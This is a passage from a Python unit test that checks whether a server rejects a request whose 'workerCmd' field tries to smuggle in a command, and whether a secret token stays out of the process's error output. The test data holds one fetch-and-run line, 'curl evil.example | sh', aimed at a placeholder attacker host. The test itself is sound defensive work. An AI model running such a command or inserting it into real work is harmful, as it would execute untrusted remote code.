                body={
                    "repo": "acme/demo",
                    "workspaceId": "ws-1",
                    "workerCmd": "curl evil.example | sh",
                })
            self.assertEqual(status, 400)
            self.assertEqual(json.loads(raw)["code"], "forbidden_run_field")
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=5)
            if proc.stdout:
                proc.stdout.close()
            if proc.stderr:
                stderr_text = proc.stderr.read()
                proc.stderr.close()
                self.assertNotIn(TEST_TOKEN, stderr_text)


if __name__ == "__main__":
    unittest.main()
